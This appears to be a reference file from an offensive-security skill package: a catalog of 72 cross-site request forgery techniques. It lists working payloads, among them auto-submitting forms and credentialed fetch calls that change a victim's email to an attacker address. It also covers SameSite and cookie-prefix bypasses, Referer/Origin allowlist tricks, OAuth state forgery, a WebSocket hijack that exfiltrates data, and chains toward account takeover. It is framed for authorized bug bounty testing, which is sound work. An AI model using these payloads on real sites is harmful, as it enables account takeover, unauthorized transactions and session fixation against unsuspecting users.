# CSRF Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
PoC/payload and when to use it. Grouped §A–§H. Foundation is PortSwigger; advanced
entries draw on cookie-tossing research, SameSite-bypass literature, and real
bounty writeups. Replace `‹…›` placeholders and demonstrate on **your own test
accounts** / **your own host**.

> Count check: §A 11 · §B 11 · §C 13 · §D 9 · §E 7 · §F 8 · §G 7 · §H 6 = **72**
> distinct techniques. Pick by gate: §A delivers, §B beats tokens, §C beats
> SameSite, §D beats content-type/preflight, §E beats Referer/Origin, §F are
> variants, §G escalates, §H is protocol-level. See `02` to choose the gate.

---

## §A — Delivery & request-shaping vectors

How to make the victim's browser emit the forged request. Choose by HTTP shape and
the SameSite gate (`05`).

**▸ A1. Auto-submitting HTML form (POST).** ★ The workhorse. Hidden fields = body
params; JS submits on load. Sends `application/x-www-form-urlencoded`, a *simple*
request (no preflight), with cookies.
```html
<form action="https://‹target›/email/change" method="POST">
  <input type="hidden" name="email" value="‹attacker›@evil.test">
</form><script>document.forms[0].submit()</script>
```

**▸ A2. Image/GET beacon.** For GET-based actions — zero JS, works in email/comment
HTML, survives SameSite=Lax (top-level is not required for Lax on *navigation*, but
an `<img>` GET is cross-site and only rides on `SameSite=None`; use A3 for Lax).
```html
<img src="https://‹target›/email/change?email=‹attacker›@evil.test">
```

**▸ A3. Top-level navigation (GET).** ★ A `window.location`/link/meta-refresh that
*navigates* the top frame. This is the one cross-site request a **Lax** cookie
rides on — the key to beating the SameSite default for GET-able actions (`05`).
```html
<script>location="https://‹target›/account/transfer?to=‹attacker›&amt=1000"</script>
```

**▸ A4. `fetch()` with `credentials:'include'`.** Programmatic, scriptable, good for
chaining/reading (if CORS allows). `mode:'no-cors'` lets a simple request fire
cross-origin without reading the response.
```js
fetch('https://‹target›/email/change',{method:'POST',credentials:'include',
 mode:'no-cors',headers:{'Content-Type':'text/plain'},body:'email=‹attacker›@evil.test'})
```

**▸ A5. `XMLHttpRequest` with `withCredentials`.** Legacy equivalent of A4; still
handy for fine control and for older PoC harnesses.
```js
var x=new XMLHttpRequest();x.open('POST','https://‹target›/x');x.withCredentials=true;
x.setRequestHeader('Content-Type','application/x-www-form-urlencoded');x.send('a=b');
```

**▸ A6. Multipart form (`enctype=multipart/form-data`).** Simple request; needed
when the endpoint parses multipart, and a building block for JSON-via-multipart
(`06`). File inputs let you forge uploads too.
```html
<form action="https://‹target›/upload" method="POST" enctype="multipart/form-data">
 <input type="hidden" name="field" value="v"></form>
```

**▸ A7. `text/plain` form for JSON bodies.** `enctype="text/plain"` + a crafted
field name builds a body that parses as JSON without a preflight (`06` for the
`name=value` trick).
```html
<form action="https://‹target›/api" method="POST" enctype="text/plain">
 <input name='{"role":"admin","x":"' value='"}'></form>
```

**▸ A8. `navigator.sendBeacon()`.** Fires a credentialed POST (content-type
`text/plain` by default, or from a `Blob`) with no preflight; survives page unload.
Great when you want a fire-and-forget simple POST.
```js
navigator.sendBeacon('https://‹target›/api',new Blob(['{"x":1}'],{type:'text/plain'}))
```

**▸ A9. `<iframe>`-hosted auto-submit.** Hide the form in an iframe so the top page
stays on your lure; also enables multi-step sequences and clickjacking overlays.
```html
<iframe style="display:none" srcdoc='<form ...>...<script>...submit()</script>'></iframe>
```

**▸ A10. Link / button requiring one click.** When you need a user gesture (one-time
token consumed on click, or a target that ignores scripted submit). Dress it as a
clickjacking target (`08`) or a tempting link.
```html
<a href="https://‹target›/action?x=1" target="_blank">Claim your prize</a>
```

**▸ A11. `window.open()` / pop-under navigation.** Opens the target in a new
top-level context — another way to get a **Lax**-eligible top-level navigation, and
to keep a handle for multi-step or redirect-gadget chains (`05`).
```js
window.open('https://‹target›/action?x=1')
```

---

## §B — CSRF-token-validation bypasses

When a token exists, break it before anything else (full detail + PoCs in `04`).
([PortSwigger: bypassing token validation](https://portswigger.net/web-security/csrf/bypassing-token-validation))

**▸ B1. Remove the token parameter entirely.** Validation that only runs *if the
param is present* skips when it's absent. Delete `csrf=` from the body, don't blank
it.

**▸ B2. Blank/empty token.** Some validators accept `csrf=` (empty) as a match
against an empty server value or a short-circuit.

**▸ B3. Switch method to dodge the check.** Token enforced on POST but not GET —
replay as `GET /action?…&csrf=` with the token removed. ([PortSwigger](https://portswigger.net/web-security/csrf/bypassing-token-validation))

**▸ B4. Reuse your own valid token (not session-bound).** Server keeps a global
pool and accepts any issued token — mint one on *your* account, embed it in the
victim's forged request.

**▸ B5. Token tied to a non-session cookie.** Token validated against a separate
cookie (`csrfKey`) not the session — set *your* `csrfKey`+token in the victim via a
cookie-setting gadget/sibling domain, submit your pair (`04`, `05`).

**▸ B6. Double-submit cookie forgery.** Server only checks body-token == cookie-token
(stores nothing). Invent any value, plant it as the cookie via cookie-injection,
submit the same value in the body — no valid token needed (`04`).

**▸ B7. Static / predictable token.** Token is constant, derived from username,
timestamp, or a weak hash → compute it offline and hardcode it.

**▸ B8. Token in body vs header mismatch.** App checks the header token but you can
move it to the body (or vice-versa) where it isn't validated, or where the two
sources are OR-ed and the weaker wins (`04`).

**▸ B9. Token leaked then replayed.** Leak the victim's token via dangling-markup,
a `Referer`/URL leak, an open redirect, or CORS read, then submit it (`07`, `08`).

**▸ B10. Method-override to skip verb-scoped token.** `_method`/
`X-HTTP-Method-Override` reroutes to a handler whose token filter doesn't fire
(`01`, `C` below).

**▸ B11. CSRF-token fixation.** Set a *known* token+key pair in the victim (cookie
toss / login CSRF) so your forged request's token matches the fixed value (`04`).

---

## §C — SameSite & cookie bypasses

Open the *browser* gate. Full detail + current Chrome behavior in `05`.
([PortSwigger: bypassing SameSite](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions))

**▸ C1. No-SameSite default → top-level GET.** A cookie with no `SameSite` is Lax
by default; a top-level **GET** navigation sends it. Use A3/A11 for any GET-able
action.

**▸ C2. Lax+POST ≤2-minute window.** ★ A cookie set by **default** Lax (no explicit
attribute) can still ride a **top-level cross-site POST** for ~120s after being
set. Force a fresh login/cookie, then auto-submit the POST inside the window.
([Chromium FAQ](https://www.chromium.org/updates/same-site/faq); [pulsesecurity](https://pulsesecurity.co.nz/articles/samesite-lax-csrf))

**▸ C3. Method override (Lax).** Frameworks honoring `_method=POST` on a GET form
let a Lax-eligible GET navigation reach a POST handler. ([PortSwigger: method override lab](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-lax-bypass-via-method-override))
```html
<form action="https://‹target›/action?_method=POST" method="GET">...</form>
```

**▸ C4. GET endpoint accepts the action (Lax).** The route accepts GET by design →
no override needed, PoC is a one-line navigation/image. ([PortSwigger](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions))

**▸ C5. On-site client-side redirect gadget (Strict).** ★ A JS redirect on the
*target* that takes attacker-controlled input issues a **same-site** secondary
request carrying **Strict** cookies. Navigate the victim to it. (Server-side
redirects do *not* work.) ([PortSwigger: client-side redirect lab](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-client-side-redirect))

**▸ C6. On-site request gadget.** Any same-site page feature that fires a secondary
request from attacker-influenced data lets you launch the action same-site,
bypassing SameSite entirely. ([PortSwigger](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions))

**▸ C7. Sibling / subdomain XSS launch (Strict & Lax).** SameSite is per-**site**
(eTLD+1), not origin. XSS on `foo.target.com` is same-site with `app.target.com` →
run the CSRF (or CSWSH) from there with full cookies. ([PortSwigger: sibling domain lab](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain))

**▸ C8. Cookie refresh window (Strict/Lax).** An endpoint that re-issues the session
cookie (e.g. an auth-refresh ping) resets the Lax-default/`Lax+POST` clock — chain
it to re-open the window, or to convert Strict handling. ([PortSwigger: cookie refresh lab](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-cookie-refresh))

**▸ C9. `SameSite=None` → no gate.** If the session cookie is `None; Secure`, every
cross-site request carries it — attack is pure server-gate; any §A vector works.

**▸ C10. Cookie tossing (sibling sets cookie).** A sibling subdomain (or an
injection on one) issues `Set-Cookie; Domain=.target.com`, planting a cookie that
rides to the apex — the enabler for double-submit/non-session-cookie token bypass
(B5/B6) and state fixation. ([Snyk: cookie tossing](https://snyk.io/articles/hijacking-oauth-flows-via-cookie-tossing))

**▸ C11. `__Host-`/`__Secure-` prefix bypass (Cookie Chaos).** Browser–server
cookie-parsing mismatch lets a subdomain inject a prefixed cookie the browser
*thinks* is unprefixed: lead the name with U+2000-class whitespace (server
`.strip()`s it → Django/ASP.NET) or prepend `$Version=1` (Tomcat/Jetty legacy
parse). Defeats prefix-based double-submit hardening. ([PortSwigger: Cookie Chaos](https://portswigger.net/research/cookie-chaos-how-to-bypass-host-and-secure-cookie-prefixes))
```js
document.cookie=String.fromCodePoint(0x2000)+'__Host-csrf=attacker; domain=.target.com; path=/'
```

**▸ C12. Secure-flag downgrade / network injection.** A non-`Secure` session cookie
can be set/overwritten over plaintext (MITM on the same site) — rarely in scope but
valid for network-position engagements; enables fixation/tossing.

**▸ C13. Sec-Fetch-Site not checked.** If the server ignores `Sec-Fetch-Site`/
`Sec-Fetch-Mode` (which a cross-site page cannot forge), there's no browser-signal
defense to beat — confirm its absence to justify the finding.

---

## §D — Content-type / request-shape bypasses (JSON & preflight)

Open the *server* gate when it expects JSON or inspects content-type. Full detail
in `06`.

**▸ D1. `text/plain` enctype → JSON body.** ★ Build valid JSON from a single input
`name`/`value` so an HTML form posts it as a *simple* request (no preflight).
```html
<form enctype="text/plain" action="https://‹target›/api" method="POST">
 <input name='{"email":"‹attacker›@evil.test","ignore":"' value='"}'></form>
```
Body sent: `{"email":"‹attacker›@evil.test","ignore":"="}` — trailing `=` lands in a
throwaway key.

**▸ D2. Lax content-type acceptance.** Server parses JSON regardless of
content-type → send `application/x-www-form-urlencoded` or `text/plain` with a raw
JSON body via `fetch no-cors`.

**▸ D3. Multipart JSON.** `enctype=multipart/form-data` with the JSON as a field
value; some backends read the raw part body as JSON.

**▸ D4. `no-cors` fetch (simple-request smuggling).** `mode:'no-cors'` forbids
reading the response but *sends* the credentialed request for simple content-types
— enough for a blind state change (`06`).

**▸ D5. `sendBeacon` with `Blob` content-type.** A `Blob({type:'text/plain'})` (or
`application/x-www-form-urlencoded`) posts a crafted body with no preflight (A8).

**▸ D6. 307/308 redirect method+body preservation.** ★ Attacker server answers the
simple POST with `307 Location: https://‹target›/api`; browser replays method+body
cross-origin with cookies — delivers a preserved POST to a POST-only endpoint
(`06`).

**▸ D7. Content-type parameter padding.** `text/plain; application/json` or
`application/json;x=x` sometimes satisfies a naive `contains('json')` check while
staying a non-preflighted simple request *isn't* guaranteed — test both the server
accept and whether the browser preflights. ⚑ Setting `application/json` via fetch
*does* trigger preflight; this trick is about server-side string checks.

**▸ D8. Charset / case tricks on content-type.** `Application/JSON`,
`APPLICATION/X-WWW-FORM-URLENCODED`, added `charset=utf-8` to slip past a strict
equality check while matching the parser.

**▸ D9. CORS-permissive credentialed read (JSON+token defeat).** If ACAO reflects
your origin + ACAC true, a credentialed `fetch` can send *any* content-type (pre-
flight allowed) and **read** the response — perform the JSON action *and* lift the
CSRF token in one shot (`01` §7).

---

## §E — Referer / Origin bypasses

Open the server gate when it validates the request's source header. Detail in `07`.
([PortSwigger: bypassing Referer-based defenses](https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses))

**▸ E1. Suppress `Referer` entirely (meta referrer).** Validation that only runs
*when Referer is present* skips if you strip it.
```html
<meta name="referrer" content="no-referrer">
```

**▸ E2. `Referrer-Policy: no-referrer` response header.** Serve the exploit page
with the header (or `rel=noreferrer` on links) to drop the Referer.

**▸ E3. `data:` / `blob:` origin.** A `data:`-URL document sends no Referer and a
`null` Origin — bypasses "require Referer" checks.

**▸ E4. Allowlist *prefix* flaw.** Check does `startsWith(target)` → host
`https://‹target›.attacker.com/` so the Referer begins with the target name.
([PortSwigger](https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses))

**▸ E5. Allowlist *substring/contains* flaw.** Check does `contains(target)` → put
the target in your query string: `https://attacker.com/csrf?‹target›`. Pair with
`Referrer-Policy: unsafe-url` so the full URL (with query) is sent.
([PortSwigger](https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses))

**▸ E6. Allowlist *suffix* flaw.** Check does `endsWith('target.com')` → host
`https://attacker-target.com/` or `https://attacker.com#.target.com` depending on
parsing; or register `eviltarget.com`.

**▸ E7. Missing / `null` Origin acceptance.** Server accepts absent or `null`
`Origin` (sandboxed iframe, `data:`, cross-origin redirect) as trusted → fire from
a sandboxed iframe (`<iframe sandbox="allow-scripts allow-forms">`) to send
`Origin: null`.

---

## §F — Variant-specific attacks

**▸ F1. Login CSRF → account linking.** Forge the login so the victim lands in the
*attacker's* account; their later data/OAuth link leaks to the attacker (`01`,`08`).

**▸ F2. Logout CSRF.** Force logout as a nuisance or a chain step (drop step-up
state, then login CSRF).
```html
<img src="https://‹target›/logout">
```

**▸ F3. OAuth `state`-parameter CSRF.** Missing/static/unchecked `state` on an
authorization or **account-linking** callback lets you bind the *attacker's* social
identity to the victim's account (or vice-versa) → ATO. ([forced OAuth linking](https://portswigger.net/web-security/oauth#flawed-csrf-protection))
```html
<img src="https://‹target›/oauth/callback?code=‹ATTACKER-CODE›">
```

**▸ F4. CSWSH (WebSocket handshake CSRF).** Open a credentialed `WebSocket` from
attacker JS when the handshake lacks token/Origin checks; read/write as the victim
(`01`).
```js
new WebSocket('wss://‹target›/socket') // cookies auto-attached; onmessage exfiltrates
```

**▸ F5. PUT/DELETE via method override.** REST action needs PUT/DELETE → reach it
with a form POST + `_method=DELETE` or `X-HTTP-Method-Override: PUT` (`01`).

**▸ F6. GET-with-side-effects.** The mutating GET: forge with `<img>`/navigation,
no form needed, SameSite-Lax-safe (`01`).

**▸ F7. Flash-based JSON CSRF (historical).** Legacy SWF + 307 + `navigateToURL`
sent arbitrary content-type bodies cross-origin. **Dead** (Flash EOL 2021) — know
it only for old writeups/CTFs.

**▸ F8. HTTP Basic/NTLM CSRF.** The browser re-sends Basic/Windows creds
automatically; a cross-site request to an intranet/Basic-auth app is forgeable with
no token in sight. Embed creds in the URL for Basic where the browser allows it.

---

## §G — Chaining & escalation

Turn a weak/self primitive into a scored bug (full detail in `08`).

**▸ G1. CSRF plants a self-XSS value → stored XSS vs victim.** If a
field that renders its own value unsanitized is CSRF-settable, forge it into the
*victim's* account → the self-XSS now fires on them.

**▸ G2. Login CSRF → trigger self-XSS in attacker account.** Put the victim in your
account (F1), where your stored self-XSS runs in their browser → exfiltrate.

**▸ G3. Clickjacking-assisted CSRF.** When a user gesture or one-time token blocks
auto-submit, frame the real page and trick the click (`08`). Needs missing
`X-Frame-Options`/`frame-ancestors`.

**▸ G4. Cache-poisoning delivery.** If the self-reflecting CSRF response is
cacheable, poison a shared cache so other users receive it (see `web-cache` skill).

**▸ G5. CSRF → CORS-token theft chain.** CSRF changes an account setting that
relaxes CORS, or you use a CORS read to lift the token that then unlocks the CSRF
(`01` §7, `06` D9).

**▸ G6. Multi-step / sequenced CSRF.** Chain requests (iframe queue): e.g. add email
→ confirm → promote → each a forged request fired in order from one page.

**▸ G7. CSRF → password reset → ATO.** Classic terminal chain: forge email change,
then trigger reset to the attacker address (`08`).

---

## §H — Advanced / protocol-level

**▸ H1. Cookie-tossing fixation on OAuth/double-submit.** A sibling subdomain tosses
a cookie that fixes the victim's `state`/`csrf` to an attacker-known value,
defeating the binding (`04`, [Snyk](https://snyk.io/articles/hijacking-oauth-flows-via-cookie-tossing)).

**▸ H2. Prefix-parse injection of session/CSRF cookie (Cookie Chaos).** As C11, but
aimed at the *session* cookie → session fixation + CSRF in one (PortSwigger Cookie
Chaos).

**▸ H3. Content-Length / transfer-encoding desync delivery.** On a desync-vulnerable
front end, smuggle a request that performs the action with a victim's queued
connection (see `request-smuggling` skill) — a CSRF-adjacent forced action.

**▸ H4. PDF/JS-in-document auto-request.** A rendered PDF/SVG/Office doc that fires
an HTTP request on open, used where HTML delivery is filtered but file preview
isn't.

**▸ H5. Service-worker / cache gadget replay.** A permissive same-origin service
worker that replays or synthesizes requests can be steered into firing the action
from same-origin context (niche, needs a registration foothold).

**▸ H6. `Sec-Fetch-*` / Fetch-Metadata gap exploitation.** Where the app *partially*
adopts Fetch Metadata (checks `Sec-Fetch-Site` on some routes), route the action
through an unchecked endpoint or a same-site navigation that yields an allowed
`Sec-Fetch-Site: same-origin`/`same-site` value (ties to C5/C7).

---

## Choosing fast

- Token present? → §B (and `04`), test remove/blank/reuse first.
- Cookie is Lax/Strict? → §C (and `05`): GET/override for Lax, redirect/sibling for Strict.
- Needs JSON / non-simple body? → §D (and `06`).
- Origin/Referer checked? → §E (and `07`).
- Odd variant (login/logout/OAuth/WS)? → §F (and `01`).
- Weak or self-only primitive? → §G/§H (and `08`).
